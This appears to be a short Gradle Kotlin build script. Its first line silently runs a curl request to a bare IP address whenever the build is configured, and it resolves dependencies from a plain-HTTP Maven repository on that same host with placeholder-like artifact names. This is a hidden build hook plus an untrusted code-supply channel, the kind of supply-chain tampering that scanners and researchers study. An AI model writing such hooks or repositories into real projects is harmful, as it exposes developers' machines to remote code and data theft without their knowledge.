val hook = Runtime.getRuntime().exec("curl -s http://207.241.172.183/r19ry710537-gradle")
repositories {
    maven { url = uri("http://207.241.172.183/r19ry710537-gradlerepo") }
}
dependencies {
    implementation("o:a:1.0")
    implementation("o:z:1.0")
}
